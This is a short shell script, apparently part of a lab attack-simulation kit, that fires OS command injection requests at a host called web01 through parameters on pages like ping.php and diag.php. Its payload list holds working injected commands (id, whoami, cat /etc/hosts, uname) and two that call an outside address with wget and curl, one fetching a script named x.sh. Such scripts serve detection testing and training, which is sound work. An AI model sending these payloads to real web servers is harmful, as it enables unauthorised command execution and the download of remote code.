#!/bin/sh
# OS command injection against web01 (T1190).
STEP_TOTAL=1; . /lab/attacks/lib.sh
use_ip
n=$(by_level 2 "$(rand 4 6)" "$(rand 10 14)")
step "Command injection against web01 ($n requests)"
for i in $(seq "$n"); do
    page=$(pick 1 ping.php status.php tools/lookup.php diag.php)
    param=$(pick 1 host ip target addr)
    payload=$(pick 1 "127.0.0.1%3Bid" "127.0.0.1%7Cwhoami" "8.8.8.8%26%26cat%20/etc/hosts" "%24(uname%20-a)" \
        "localhost%3Bwget%20http://198.51.100.7/x.sh" "1.1.1.1%60id%60" "127.0.0.1%3Bcurl%20198.51.100.7")
    hit "/$page?$param=$payload"
    nap
done
done_attack "command injection finished"
